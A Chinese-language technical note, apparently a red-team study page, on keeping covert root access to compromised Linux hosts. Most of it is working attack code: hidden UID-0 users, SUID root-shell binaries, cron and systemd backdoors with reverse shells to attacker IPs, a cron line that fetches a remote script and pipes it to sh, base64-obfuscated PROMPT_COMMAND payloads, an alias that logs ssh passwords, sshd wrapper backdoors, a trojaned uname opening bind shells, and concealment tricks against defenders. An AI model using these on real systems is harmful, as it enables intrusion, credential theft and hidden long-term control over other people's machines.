---
created: 2025-08-02T00:02
updated: 2026-12-12T16:43
---
我们可以直接简单的把权限维持理解为我们在目标上安装了一个后门，权限维持的目的是保证自己的权限不会掉，能够持续控制住目标。
权限维持的一个重要前提是获取到高权限（root），才能进行后续的添加用户、公钥等操作
## 用户后门
### 添加普通用户
在/etc/passwd或/etc/shadow中直接添加对应的用户信息
```bash
# 填充/etc/passwd时使用的格式
ppop:$6$r5djXd/pWGB3mtO1$JfrOk9YowRDClrf9xCda/mrbyCPq.TmmVeL7WoRr8.w8Mg6exPDGeOZnl6iy3pTMmr0NGMXUdZ9OkhRZeGZBa1:0:0:::/bin/bash

# 填充/etc/shadow时使用的格式
backdoor:$6$mknCNJsr7NAFtMBz$i47pQgNhxEDhsBTc.QjmHgowMxHZWDRgAWVvJWmLgaX31zJEKTU1GANnOGCRhC29KfgiMLvusLbU8eDHhi6PL0:19000:0:99999:7:::
```

```bash
# 使用openssl生成随机密码
openssl passwd -6
Password:
Verifying - Password:
$6$1mqNsyOY/cisCHkg$0lWKcS6gt4gVKDr3nROJPHs7jP8rPFfi0.wwkx/eJexmr/2XjZngkTZKJHnS9Jwbt3/DOrbX.3373KnuU55cB1

# 使用mkpasswd生成随机密码
mkpasswd -m sha-512 123456
$6$yeNhaLC.wWbVSh5R$wriXHWMKqAo/DmynCKgPTCVfyFgzUxmG/WlE9VQZZ50RbAGGpxsXiOw6NplQFyWgNVCLp7rV3cWxGKmb31Kt.0
```
### 添加root权限用户
```shell
useradd -p "$(openssl passwd -1 -salt 'salt' 123456)" -o -u 0 -g root -G root -s /bin/bash -d /home/test guest

-p "$(openssl passwd -1 -salt 'salt' 123456)"：指定用户的加密密码
-o：允许创建重复 UID 的用户
-u 0：设置用户的 UID 为0
-g root：设置用户的主组为root
-G root：设置用户的附加组列表，这里仅添加root
-s /bin/bash：设置用户的登录shell
-d /home/test：设置用户的家目录
```
修改当前用户密码：
```bash
生成随机密码（赋值给变量 `pw`），显示并修改密码
pw=$(tr -dc 'A-Za-z0-9' </dev/urandom | head -c 32); echo "$pw"; echo "$USER:$pw" | chpasswd
```
添加普通用户：
```shell
useradd -p `openssl passwd -1 -salt 'salt' 123456` guest -s /bin/bash
```
在某些情况下，目标主机不允许root用户远程登陆，这时可以创建低权限用户，然后设置一些可提权的文件。
#### 设置suid文件：
当⼀个文件所属主的x标志位s(set uid简称suid)时，**且所属主为root时，当执行该文件时，其实是以root身份执⾏的**。必要条件：
1. SUID权限仅对二进制程序有效
2. 执行者（当前用户）对于该程序需要具有x（可执行）权限
3. 本权限(suid权限)仅在执行该程序的过程中有效
4. 在执行过程中执行者将具有该程序拥有者的权限
为find命令添加suid权限：
```bash
chmod u+s /usr/bin/find
```
此时可以看到该文件前边带“ s ”，且整个文件存在“ 红底 ”。
![1703213859233-beca5673-9f89-46a2-9168-c1ba575ba6b1.png](image_Linux权限维持/1703213859233-beca5673-9f89-46a2-9168-c1ba575ba6b1-632399.png)
查找suid提权变量，发现存在find命令：
> suid提权命令参考网址：[GTFOBins](https://gtfobins.github.io/)
```bash
find / -user root -perm -4000 -print 2>/dev/null
```
![1703214219778-a0151e5c-5506-40ce-9c30-e6a4e05bf9e2.png](image_Linux权限维持/1703214219778-a0151e5c-5506-40ce-9c30-e6a4e05bf9e2-143598.png)
使用find命令进行提权：
> bash2 针对 suid 有一些护卫的措施，使用-p参数来获取一个root shell。
```bash
find . -exec /bin/sh -p \; -quit
```
![1703214258718-017c7824-7c5f-4651-a581-f10a86c61007.png](image_Linux权限维持/1703214258718-017c7824-7c5f-4651-a581-f10a86c61007-773612.png)
除了使用系统自带的一些文件之外，也可以自己写一些可执行文件，然后赋予suid权限，以下是一个C语言的后门：
```c
#include <unistd.h>
void main(int argc, char *argv[])
{
    setuid(0);
    setgid(0);
    if(argc > 1)
        execl("/bin/sh", "sh", "-c", argv[1], NULL);
    else
        execl("/bin/sh", "sh", NULL);
}
```
编译：
```c
gcc backdoor.c -o backdoor
```
复制到/bin目录下或其他目录：
```c
cp backdoor /bin/
```
赋予suid权限：
```c
chmod u+s /bin/backdoor
```

![1703553381964-89af92fe-5d04-4984-9abf-a88cda14cbf8.png](image_Linux权限维持/1703553381964-89af92fe-5d04-4984-9abf-a88cda14cbf8-469113.png)

使用低权限lan执行该程序：

```c
/bin/backdoor
bash -i
```

![1703553492130-80c45f25-1671-4a09-8cd9-158c919e367b.png](image_Linux权限维持/1703553492130-80c45f25-1671-4a09-8cd9-158c919e367b-391027.png)

简介版的C后门：

```c
echo 'int main() { setresuid(0,0,0); system("/bin/sh"); }' > privshell.c
```

然后编译，给予执行权限并设置suid标志位：

```c
gcc -o privshell privshell.c
chmod u+s privshell
```

编译时出现以下警告，但不影响：

![1703571358757-d98d7f34-5155-4612-90a1-2a8c37ce8612.png](image_Linux权限维持/1703571358757-d98d7f34-5155-4612-90a1-2a8c37ce8612-105957.png)

普通用户执行suid后门获取root权限：

![1703571315022-4b0709ef-c8f5-46fa-9094-6521d77df81b.png](image_Linux权限维持/1703571315022-4b0709ef-c8f5-46fa-9094-6521d77df81b-886748.png)

调整后的代码：

```c
#include <unistd.h>
#include <stdlib.h>

int main() {
    setresuid(0, 0, 0);
    system("/bin/sh");
    return 0;
}
```

使用echo命令写入：

```c
echo '#include <unistd.h>
#include <stdlib.h>

int main() {
    setresuid(0, 0, 0);
    system("/bin/sh");
    return 0;
}' > test.c
```

#### 将用户添加到sudo组：
参考文章：[sudoers的深入剖析与用户权限控制](https://segmentfault.com/a/1190000007394449)

将backuser添加到sudo组：

```bash
usermod -aG sudo backuser
```

查看sudo组中的用户：

```bash
getent group sudo
```

![1703213186278-8bd73ce6-3a22-4bac-848a-fc727f929aa2.png](image_Linux权限维持/1703213186278-8bd73ce6-3a22-4bac-848a-fc727f929aa2-967283.png)

可以直接通过`sudo su`命令进行提权：

![1703212946271-294dbc55-7244-44ed-8d4d-886b7b346269.png](image_Linux权限维持/1703212946271-294dbc55-7244-44ed-8d4d-886b7b346269-230830.png)

#### 启用nologin用户
参考文章：
1、[Unix/Linux系统下的nobody用户与nologin详细介绍](https://www.yisu.com/zixun/156143.html)
2、[如何利用nologin的账号进行登录——以Apache为例](https://cloud.tencent.com/developer/article/1663326)
这里以www-data用户为例，查看当前www-data用户，目前不具备登录权限：
![1703215773345-6500fe2a-453d-4396-bd3f-591dcfcfd487.png](image_Linux权限维持/1703215773345-6500fe2a-453d-4396-bd3f-591dcfcfd487-668486.png)
将nologin改成bash
```bash
usermod -s /bin/bash www-data
```
查看当前www-data用户，目前已经具备登录权限：
![1703223742690-b9714d41-3d00-4615-8e11-d660b6d9ff2b.png](image_Linux权限维持/1703223742690-b9714d41-3d00-4615-8e11-d660b6d9ff2b-211582.png)
然后再给www-data用户设置一个密码：
```bash
passwd www-data
```
![1703223829323-1a1bc62e-a660-4253-9372-5e7f70de9a0a.png](image_Linux权限维持/1703223829323-1a1bc62e-a660-4253-9372-5e7f70de9a0a-539721.png)
远程登录测试一下，登录成功。
```bash
ssh www-data@10.3.4.63
```
![1703223908318-6274e511-bc9c-44d9-8e0f-388e6f2f7b8e.png](image_Linux权限维持/1703223908318-6274e511-bc9c-44d9-8e0f-388e6f2f7b8e-593510.png)
提权一下试试：
```bash
find . -exec /bin/sh -p \; -quit
```
提权成功：
![1703223979699-07a0ce30-58de-486a-b219-661325da092c.png](image_Linux权限维持/1703223979699-07a0ce30-58de-486a-b219-661325da092c-382418.png)

## 定时任务(Crontab)后门
crontab命令常见于Unix和Linux的操作系统之中，用于设置周期性被执行的指令。该命令从标准输入设备读取指令，并将其存放于“crontab”文件中，以供之后读取和执行。通常，crontab储存的指令被守护进程激活。crond 常常在后台运行，每一分钟检查是否有预定的作业需要执行。这类作业一般称为cron jobs。新建shell脚本，利用脚本进行反弹。
1. 确认crontab是否安装：
执行 crontab -l 命令如果报 command not found，就表明没有安装。
2. 安装 crontab:
Ubuntu安装
```shell
更新软件源：apt update
安装：apt install cron

启动：service cron start
重启：service cron restart
停止：service cron stop
检查状态：service cron status
查询cron可用的命令：service cron
检查Cronta工具是否安装：crontab -l

```
CentOS安装：
```shell
yum install vixie-cron
yum install crontabs

service crond start     //启动服务
service crond stop      //关闭服务
service crond restart   //重启服务
service crond reload    //重新载入配置
service crond status    //查看crontab服务状态
chkconfig --level 345 crond on		//添加开机自启动项
```
### 利用
#### 方式一
1. 创建shell脚本，例如在/etc/shell.sh
```shell
#!/bin/bash
bash -i >& /dev/tcp/192.168.28.131/12345  0>&1
```
2. crontab -e 设置定时任务：
```shell
#每一分钟执行一次
*/1 * * * * root /etc/shell.sh

# 重启crond服务，然后就可以用nc接收shell
service crond restart
```
3. <font style="color:rgb(51, 51, 51);">当</font>crontab -e 设置定时任务不生效时，可通过编辑/etc/crontab添加如下配置：
```shell
*/1 * * * * root /etc/shell.sh

# 重启crond服务
systemctl restart crond
```

#### 方式二
cron表达式在线生成：[http://qqe2.com/cron](http://qqe2.com/cron)
```shell
(crontab -l;echo '*/1 * * * * /bin/bash /tmp/1.elf;/bin/bash --noprofile -i')|crontab -
```
这样执行会在crontab列表里出现，如果是如上执行的话，管理员执行crontab -l就能看到执行的命令内容不是特别隐蔽。

那么就有了一个相对的高级用法，下面命令执行后会显示"no crontab for root"。其实就达到了一个隐藏的效果，这时候管理员如果执行 crontab -l 就会看到显示"no crontab for root":

```shell
(crontab -l;printf "*/1 * * * * /bin/bash /usr/local/tomcat/temp/1.sh;/bin/bash --noprofile -i;\rno crontab for `whoami`%100c\n")|crontab -
```
实际上是他将 cron 文件写到文件中,而 crontab -l 就是列出了该文件的内容:
```shell
/var/spool/cron/crontabs/root
```
直接使用cat命令无法查看到定时任务内容，使用`cat -A /var/spool/cron/crontabs/root `就可以看到隐藏的后门。
这几个路径都可以存放cron执行脚本,对应的时间不同 ：
```shell
/etc/cron.d/ 
/etc/cron.daily/ 
/etc/cron.weekly/ 
/etc/cron.hourly/ 
/etc/cron.monthly/ 
```
如果不需要执行后门程序的话，也可以直接反弹shell：
```c
(crontab -l;printf "*/5 * * * * exec9<> /dev/tcp/localhost/8080&&exec0<&9&&exec1>&92>&1&&/bin/bash --noprofile –I;rno crontab for `whoami`%100cn")|crontab –
```
#### 方式三
```
*/11 * * * * wget -O - -q http://<malicious_url>/pics/logo.jpg|sh
*/5 * * * * curl http://<malicious_url>/malicious.png -k|dd skip=2446 bs=1|sh
```
## systemd服务后门
> Ubuntu 18.08经测试可用，CentOS 7系统未测试。
### 创建后门
1. 创建服务描述文件：
```c
cd /usr/lib/systemd/system

touch backdoor.service
```
2. 其中/root/re22为可执行的后门程序
```
# backdoor.service文件
[Unit]

Description=Very important backdoor.

After=network.target

[Service]

Type=forking

ExecStart=/root/re22 >/dev/null 2>&1

ExecReload=

ExecStop=

PrivateTmp=true

[Install]

WantedBy=multi-user.target
```
3. 给予执行权限：
```c
chmod +x /usr/lib/systemd/system/backdoor.service
```
4. 重新读取服务信息，使服务生效：
```c
systemctl daemon-reload
```
### 攻击者监听本地端口
```c
nc -lvnp 5555
```
### 被控端启动后门
```c
systemctl enable backdoor
systemctl start backdoor
```
### 攻击者获得shell
攻击机开启监听：
```c
nc -lvnp 12345
```
![1703560706155-60020a8f-1885-4b50-b1b8-ecdc6e45b2ef.png](image_Linux权限维持/1703560706155-60020a8f-1885-4b50-b1b8-ecdc6e45b2ef-037698.png)

# Shell配置相关
## PROMPT_COMMAND
bash提供了一个环境变量PROMPT_COMMAND,这个变量会在你执行命令前执行一遍
1. 先在攻击机上监听6666端口：
```shell
nc -lvnp 6666
```
2. 然后在目标机器上执行命令，也可以用来反弹shell：
格式如：
```shell
export PROMPT_COMMAND="(命令 &) 2> /dev/null;unset PROMPT_COMMAND"

命令  &：这是将这条命令后台执行；
(命令 &) 2> /dev/null：这里括起开是让里面执行完，将错误不输出在控制台上；
unset  PROMPT_COMMAND：这里执行完就删掉。
```
### 示例1-本地端口监听：
在目标主机中直接执行：
```shell
export PROMPT_COMMAND="lsof -i:1025 &>/dev/null || (python -c \"exec('aW1wb3J0IHNvY2tldCxvcyxzeXMKcz1zb2NrZXQuc29ja2V0KCkKcy5iaW5kKCgiIiwxMDI1KSkKcy5saXN0ZW4oMSkKKGMsYSk9cy5hY2NlcHQoKQp3aGlsZSAxOgogZD1jLnJlY3YoNTEyKQogaWYgJ2V4aXQnIGluIGQ6CiAgcy5jbG9zZSgpCiAgc3lzLmV4aXQoMCkKIHI9b3MucG9wZW4oZCkucmVhZCgpCiBjLnNlbmQocikK'.decode('base64'))\" 2>/dev/null &)"
```
base64解码后：
```python
import socket,os,sys
s=socket.socket()
s.bind(("",1025))
s.listen(1)
(c,a)=s.accept()
while 1:
 d=c.recv(512)
 if 'exit' in d:
  s.close()
  sys.exit(0)
 r=os.popen(d).read()
 c.send(r)
```

![1703233252704-38b11cd3-07ca-44c2-a5c8-16e7a6407bcb.png](image_Linux权限维持/1703233252704-38b11cd3-07ca-44c2-a5c8-16e7a6407bcb-057282.png)
在攻击机中使用nc进行连接：
```shell
nc 10.3.4.63 1025
```
![1703230471258-aaa1de36-6354-4f15-b511-85c5efc1bee8.png](image_Linux权限维持/1703230471258-aaa1de36-6354-4f15-b511-85c5efc1bee8-802769.png)
使用`echo $PROMPT_COMMAND`查看环境变量：
![1703230627315-1c6f474c-6536-49a0-b171-f143f0d8d05f.png](image_Linux权限维持/1703230627315-1c6f474c-6536-49a0-b171-f143f0d8d05f-013966.png)
清除环境变量：`unset PROMPT_COMMAND`
![1703230702181-f58de457-b7e4-40e5-817a-02dee703074e.png](image_Linux权限维持/1703230702181-f58de457-b7e4-40e5-817a-02dee703074e-260631.png)
### 示例2-反弹shell
攻击机开启监听：`nc -lvnp 12345`
目标靶机中执行：
```shell
export PROMPT_COMMAND="(0<&196;exec 196<>/dev/tcp/10.3.4.62/12345; sh <&196 >&196 2>&196 &) 2> /dev/null;unset PROMPT_COMMAND"
```
![1703230900675-105b493a-3312-4340-9b62-9d4a6a786731.png](image_Linux权限维持/1703230900675-105b493a-3312-4340-9b62-9d4a6a786731-880933.png)
因为末尾添加了unset PROMPT_COMMAND命令，所以一旦断开连接，则无法再次连接。做权限维持的时候，可以将这条命令去掉，当受害者每执行一次命令，就会触发一次后门进行反弹shell。
### 示例3-python反弹shell
格式如下：
```shell
export PROMPT_COMMAND="lsof -i:1025 &>/dev/null || (python -c \"exec('encoded_payload'.decode('base64'))\" 2>/dev/null &)"

python -c： 这部分表示运行一行 Python 代码。 -c 选项用于在命令行中提供 Python 代码。
exec()： 这是 Python 中的一个内建函数，用于执行动态生成的 Python 代码。
'encoded_payload'.decode('base64')： 这是一个字符串，其中的 encoded_payload 是一个经过 Base64 编码的字符串。decode('base64') 将这个经过 Base64 编码的字符串解码成原始字符串。
```
攻击机开启监听：`nc -lvnp 5555`
目标主机执行下面python命令：
```shell
python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.3.4.62",5555));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/bash","-i"]);'
```
![1703231920253-35fd1a06-9f5a-4a1a-9b59-1346d4080730.png](image_Linux权限维持/1703231920253-35fd1a06-9f5a-4a1a-9b59-1346d4080730-836457.png)
对反弹shell的命令进行base64编码，得到：
```shell
aW1wb3J0IHNvY2tldCxzdWJwcm9jZXNzLG9zCnM9c29ja2V0LnNvY2tldChzb2NrZXQuQUZfSU5FVCxzb2NrZXQuU09DS19TVFJFQU0pOwpzLmNvbm5lY3QoKCIxMC4zLjQuNjIiLDU1NTUpKTsKb3MuZHVwMihzLmZpbGVubygpLDApOwpvcy5kdXAyKHMuZmlsZW5vKCksMSk7Cm9zLmR1cDIocy5maWxlbm8oKSwyKTsKcD1zdWJwcm9jZXNzLmNhbGwoWyIvYmluL2Jhc2giLCItaSJdKTs=
```

![1703233350084-b18a229a-423a-48b3-ab92-6fe49c832b80.png](image_Linux权限维持/1703233350084-b18a229a-423a-48b3-ab92-6fe49c832b80-267584.png)
替换环境变量中的payload：
**<font style="color:#DF2A3F;">但是，无法反弹shell。</font>**

```shell
export PROMPT_COMMAND="lsof -i:1025 &>/dev/null || (python -c \"exec('aW1wb3J0IHNvY2tldCxzdWJwcm9jZXNzLG9zCnM9c29ja2V0LnNvY2tldChzb2NrZXQuQUZfSU5FVCxzb2NrZXQuU09DS19TVFJFQU0pOwpzLmNvbm5lY3QoKCIxMC4zLjQuNjIiLDU1NTUpKTsKb3MuZHVwMihzLmZpbGVubygpLDApOwpvcy5kdXAyKHMuZmlsZW5vKCksMSk7Cm9zLmR1cDIocy5maWxlbm8oKSwyKTsKcD1zdWJwcm9jZXNzLmNhbGwoWyIvYmluL2Jhc2giLCItaSJdKTs='.decode('base64'))\" 2>/dev/null &)"
```
单独执行python命令可以反弹shell：
```shell
python -c \"exec('aW1wb3J0IHNvY2tldCxzdWJwcm9jZXNzLG9zCnM9c29ja2V0LnNvY2tldChzb2NrZXQuQUZfSU5FVCxzb2NrZXQuU09DS19TVFJFQU0pOwpzLmNvbm5lY3QoKCIxMC4zLjQuNjIiLDU1NTUpKTsKb3MuZHVwMihzLmZpbGVubygpLDApOwpvcy5kdXAyKHMuZmlsZW5vKCksMSk7Cm9zLmR1cDIocy5maWxlbm8oKSwyKTsKcD1zdWJwcm9jZXNzLmNhbGwoWyIvYmluL2Jhc2giLCItaSJdKTs='.decode('base64'))
```
## alias后门
可以通过alias命令来执行特定的命令时静默运行其他程序，从而达到启动后门，记录键值等作用。2个实例：
1. 修改ssh命令，利用strace，使其具有记录ssh对read、write、connect调用的功能：
```python
alias ssh='strace -o /tmp/sshpwd-`date    '+%d%h%m%s'`.log -e read,write,connect  -s2048 ssh'
```
2. 利用守护进程回弹shell
```python
alias cat='cat&&/root/.shell'
```
回弹shell的c语言版脚本：
```c
#include <stdio.h>
#include <unistd.h>
#include <sys/types.h>
#include <sys/socket.h>
#include <arpa/inet.h>
#include <signal.h>
#include <dirent.h>
#include <sys/stat.h>
#include <stdlib.h>

int tcp_port = 12345;
char *ip = "10.3.4.97";

void reverse_shell(){
        int fd;
        if ( fork() <= 0){
                struct sockaddr_in addr;
                addr.sin_family = AF_INET;
                addr.sin_port = htons(tcp_port);
                addr.sin_addr.s_addr = inet_addr(ip);

                fd = socket(AF_INET, SOCK_STREAM, 0);
                if ( connect(fd, (struct sockaddr*)&addr, sizeof(addr)) ){
                        exit(0);
                }

                dup2(fd, 0);
                dup2(fd, 1);
                dup2(fd, 2);
				char *args[] = {"/bin/bash", NULL};
				execve("/bin/bash", args, NULL);
        }
        return;
}

int main(int argc, char const *argv[])
{
        reverse_shell();
        return 0;
}
```
使用nc监听回弹的shell。，需要使用gcc编译成可执行程序，命令如下：
```c
gcc -o shell shell.c

# 参数说明
-static 告诉编译器和链接器生成一个静态可执行文件，其中包含所有必需的库的副本，方便在其他主机上执行。
```
攻击机上开启监听：
![1703559227797-faaadf56-e2d1-4e74-8f3c-fc7113ed69d0.png](image_Linux权限维持/1703559227797-faaadf56-e2d1-4e74-8f3c-fc7113ed69d0-531027.png)
# rc/init 脚本


# Rootkit
根据搜索情况来看，一般水平的rootkit很容易将系统环境搞崩，而高质量的Rootkit不太容易找，因此如非迫不得已，不是很建议直接使用这种方法。如果能单独进行定制，是另外一种情况。这里暂时先给出一个收集的rootkit库：[https://github.com/d30sa1/RootKits-List-Download](https://github.com/d30sa1/RootKits-List-Download)

## eBPF Rootkit
[ebpfkit](https://github.com/Gui774ume/ebpfkit)
[TripleCross](https://github.com/h3xduck/TripleCross)
## LKM Rootkit
[Reptile](https://github.com/f0rb1dd3n/Reptile)
[Diamorphine](https://github.com/m0nad/Diamorphine)

# 其他类型
## SSH后门
### SSH软连接
经典后门：对sshd建立软链接，即可使用任意密码登录。
在sshd服务配置启用PAM认证的前提下，PAM配置文件中控制标志为sufficient时，只要pam_rootok模块检测uid为0（root）即可成功认证登录。
一是sshd服务启用PAM认证机制，在/etc/ssh/sshd_config文件中，设置UsePAM 为yes。如果不启用PAM，系统严格验证用户密码，不能建立后门。
二是在/etc/pam.d/目录下，对应文件里包含"auth sufficient pam_rootok.so"配置，只要PAM配置文件中包含此配置即可SSH任意密码登录。
最重要的一个前提是，目标主机开启SSH服务，而且允许root用户远程登录。
```shell
service ssh status
service ssh start
service ssh restart
```
#### 利用
1. 查看ssh的状态与配置文件，若无下列配置则添加；
```shell
Port 22
PermitRootLogin yes
```
2. 启用PAM认证机制，在/etc/ssh/sshd_config文件中，设置UsePAM 为yes。
```shell
cat /etc/ssh/sshd_config | grep UsePAM
UsePAM yes
```
3. 在/etc/pam.d/su中添加一下配置：
```shell
auth sufficient pam_rootok.so
```
4. 在目标机器中，执行命令，创建后门：
> 在应急响应类型出题中，由于Linux重启后会清除/tmp目录下所有的文件，所以通常将以下命令添加在/etc/rc.local启动项中。
```shell
ln -sf /usr/sbin/sshd /tmp/su;/tmp/su -oPort=8888
```
5. 在任意一台机器即可任意密码登录：
```shell
ssh root@x.x.x.x -p 8888
```
![1703212395555-240e132c-a30c-4d77-a8b6-31bd1e502d22.png](image_Linux权限维持/1703212395555-240e132c-a30c-4d77-a8b6-31bd1e502d22-131398.png)
此时当蓝队进行进程排查的时候，会发现8888端口运行着su命令，这是比较危险的一件事，所以我们需要对软连接的名称进行修改替换，达到低调隐藏的效果。格式应该如下：
```shell
ln -sf /usr/sbin/sshd /tmp/xxxxxx;/tmp/xxxxxx -oPort=[后门端口]
```
那么其中的xxxxxx,就是符合后门条件的文件,找到这些符合后门条件的文件的命令如下:
```shell
find /etc/pam.d |xargs grep "pam_rootok"
```
比如出现了如下内容,即可说明这些文件是符合软链接后门的。
![1703227214890-8ee9d224-bafd-441f-ac48-ba9ce1a2f749.png](image_Linux权限维持/1703227214890-8ee9d224-bafd-441f-ac48-ba9ce1a2f749-978971.png)
那么我们就可以设置如下软链接:
```shell
ln -sf /usr/sbin/sshd /tmp/chsh;/tmp/chsh -oPort=23333
ln -sf /usr/sbin/sshd /tmp/chfn;/tmp/chfn -oPort=23334
ln -sf /usr/sbin/sshd /tmp/runuser;/tmp/runuser -oPort=23335
```
![1703227266282-5d71afcb-bd7c-4b49-a33a-0e476d3ceb24.png](image_Linux权限维持/1703227266282-5d71afcb-bd7c-4b49-a33a-0e476d3ceb24-153946.png)
连接测试，均可以正常连接：
![1703227291807-e2e335f4-0233-4c94-8961-86d33baec678.png](image_Linux权限维持/1703227291807-e2e335f4-0233-4c94-8961-86d33baec678-324423.png)
**排查：**
查看端口连接状态：
```shell
netstat -anplt
```
会发现8888端口运行着su命令，很容会引起蓝队的警觉，但是23333，23334和23335上的SSH软链接的后门进程则不会引起关注。
![1703227549103-21a48a04-babe-4e95-802c-0e7484076915.png](image_Linux权限维持/1703227549103-21a48a04-babe-4e95-802c-0e7484076915-786087.png)
 使用`kill -s 9 PID` 命令结束进程即可清除后门。
### SSH公钥免密登录
在客户端上生成一对公私钥，然后把公钥放到服务器上（~/.ssh/authorized_keys），保留私钥。当ssh登录时，ssh程序会发送私钥去和服务器上的公钥做匹配。如果匹配成功就可以登录了。
需要注意的是，还要给密钥文件设置权限。一般来说： 	 
- 对.ssh目录设置700权限 	 	
- 对id_rsa,authorized_keys文件设置600权限 	
- 对id_rsa.pub,known_hosts文件设置644权限
**所以，权限设置不对的话ssh登陆不上Linux系统，或出现使用私钥登录时，还需要输入密码。**
1. 在攻击机中生成一对公私钥，直接默认三次回车即可；
```shell
ssh-keygen -t rsa
```
其中 id_rsa为私钥，id_rsa.pub为公钥，接下来打开id_rsa.pub，将内容复制到服务器。将id_rsa.pub的内容追加到**被控主机**的/root/.ssh/authorized_keys内，配置完成。
![1703224110558-6d854c25-1d9e-4441-9bf4-665702175c77.png](image_Linux权限维持/1703224110558-6d854c25-1d9e-4441-9bf4-665702175c77-080662.png)
查看id_rsa.pub私钥文件内容。
![1703224176055-a002df43-8603-4adf-8935-0dabb599e07e.png](image_Linux权限维持/1703224176055-a002df43-8603-4adf-8935-0dabb599e07e-637119.png)
2. 若目标主机无/root/.ssh/authorized_keys文件：
```shell
mkdir .ssh
touch authorized_keys

# 用重定向进行将公钥写入
echo "公钥内容" >> authorized_keys
```
![1703224313709-82e971ea-abb7-4f41-9323-ab3cdaeb985e.png](image_Linux权限维持/1703224313709-82e971ea-abb7-4f41-9323-ab3cdaeb985e-746902.png)
3. 完成上述操作后，在攻击机进行登录验证，连接目标服务器：
> 如果默认使用 .ssh 下的私钥 则不用加 -i 选项来特别指出使用的秘钥。
```shell
ssh root@10.3.4.63 -i /root/.ssh/id_rsa
```
发现需要输入密码，这是由于目标主机中密钥文件权限设置不对导致的。
![1703224427570-90a1c37f-dde3-4c6f-bc7f-b69dcaabf65e.png](image_Linux权限维持/1703224427570-90a1c37f-dde3-4c6f-bc7f-b69dcaabf65e-245475.png)
4. 检查目标主机中的.ssh目录和密钥文件权限：
.ssh目录权限为700，满足要求：
![1703224694848-213ada6c-ff6f-4358-befb-ac3236899274.png](image_Linux权限维持/1703224694848-213ada6c-ff6f-4358-befb-ac3236899274-451996.png)
密钥文件权限（600和644）满足要求：
![1703224811793-f95635f7-682e-424c-849d-a9c679e7bd08.png](image_Linux权限维持/1703224811793-f95635f7-682e-424c-849d-a9c679e7bd08-988030.png)
5. 检查ssh配置文件是否允许使用密钥登录：
有时，SSH服务器可能配置为要求双重身份验证，即使你使用密钥也需要提供密码。在SSH服务器上检查 **/etc/ssh/sshd_config** 文件以确保配置正确。确保以下配置设置：
```plain
ChallengeResponseAuthentication no
PubkeyAuthentication yes
PasswordAuthentication no
UsePAM no
```
> 经测试，UsePAM yes的配置也可以保证私钥连接成功。
检查相关的配置：
```plain
cat /etc/ssh/sshd_config|grep ChallengeResponseAuthentication
cat /etc/ssh/sshd_config |grep PubkeyAuthentication
cat /etc/ssh/sshd_config|grep PasswordAuthentication
cat /etc/ssh/sshd_config|grep UsePAM
```
![1703225084533-72e6675f-1be3-4e21-be61-099034065dd1.png](image_Linux权限维持/1703225084533-72e6675f-1be3-4e21-be61-099034065dd1-236874.png)
修改SSH服务器配置后，然后重新启动SSH服务。
```bash
service ssh restart
```
再次测试，连接成功：
![1703226159014-9c9575c5-aec3-450a-a626-f70479b22d5e.png](image_Linux权限维持/1703226159014-9c9575c5-aec3-450a-a626-f70479b22d5e-002932.png)
### SSH Wapper 后门
#### 利用
> 在ubuntu系统中，
<font style="color:rgb(51, 51, 51);">指定源端口为 13377 就可以无密码连接ssh了：</font>
> <font style="color:rgb(119, 119, 119);">注意： \x00\x004A是13377的大端形式</font>
```plain
cd /usr/sbin/

# 1. 对sshd程序做备份
mv sshd ../bin
vim sshd 
# 2. 编辑sshd内容为以下

#!/usr/bin/perl
exec"/bin/sh" if(getpeername(STDIN)=~/^..4A/);
exec{"/usr/bin/sshd"}"/usr/sbin/sshd",@ARGV;

# 3. 保存退出编辑，赋予文件可执行权限
chmod u+x sshd
# 4. 重启sshd
service sshd restart
```
<font style="color:rgb(51, 51, 51);">如果你想修改这个源端口，设置成自己喜欢的，可以使用以下代码来实现 ，注意要python3来运行。</font>
```plain
import struct
buffer = struct.pack('>I',13377)
print(buffer)
```

![1703234113884-1acd75f6-b349-44f6-b912-06a2b3bb1a8e.png](image_Linux权限维持/1703234113884-1acd75f6-b349-44f6-b912-06a2b3bb1a8e-775928.png)
这里的sourceport可以进行修改，但是需要使用python的struct标准库实现。经测试，似乎只有`\x00\x00`开头的端口号才能连接成功。
```python
python
>>> import struct
>>> buffer = struct.pack('>I6',19256)
>>> print repr(buffer)
'\x00\x00LF'
>>> buffer = struct.pack('>I6',13377)
>>> print buffer
4A
```
解密：
```python3
import struct

print(repr(struct.unpack('>I', b'\x00\x004A')))
```

```python2
import struct

print repr(struct.unpack('>I6', '\x00\x004A'))
```
![1703233931534-7a2050d8-d13f-4e40-aa6a-28243f81a49e.png](image_Linux权限维持/1703233931534-7a2050d8-d13f-4e40-aa6a-28243f81a49e-325251.png)
客户端执行：
需要先执行apt install socat安装soccat：
```plain
socat STDIO TCP4:10.3.4.63:22,sourceport=13377
```
![1703233931531-0ac5bff1-1f40-442e-aa1f-9f21a044e508.png](image_Linux权限维持/1703233931531-0ac5bff1-1f40-442e-aa1f-9f21a044e508-956346.png)
**排查：**
如果想彻底恢复的话，需要进行ssh服务的重装
```python
ls -al /usr/sbin/sshd
cat /usr/sbin/sshd
```
## ICMP后门
项目地址：[prism](https://github.com/andreafabrizi/prism)
## DNS后门
项目地址:[dnscat2](https://github.com/iagox86/dnscat2)
即使在最苛刻环境下，目标肯定也会允许DNS去解析外部或者内部的domain。这就可以作为一个C2通道。command和数据夹杂在DNS查询和响应头中，所以检测起来很困难，因为命令都隐藏在正常的流量里面。  
使用dnscat2有各种优点：
+ 支持多个会话
+ 流量加密
+ 使用密钥保护MiTM攻击
+ 直接从内存运行PowerShell脚本

## 伪造unmae命令
1. 创建后门脚本文件
```c
touch /usr/local/bin/uname
```
2. `vim /usr/local/bin/uname`编辑文件，加入下面的内容：
```c
#!/bin/bash
nc.traditional -l -v -p 4444 -e /bin/bash 2>/dev/null &
socat TCP4-Listen:3177,fork EXEC:/bin/bash 2>/dev/null &
socat SCTP-Listen:1177,fork EXEC:/bin/bash 2>/dev/null &
perl -MIO -e'=new IO::Socket::INET(LocalPort=>1337,Listen=>1);while(=->accept()){/usr/local/bin/uname=<>;print  ;}' 2>/dev/null &
/bin/uname $@
```
保存退出。上面的四条监听端口的命令选择执行其中一条就可以。
管理员运行被冒充的命令：`uname -a`
可以看到，执行是正常的。但是端口也暗中开始监听了：
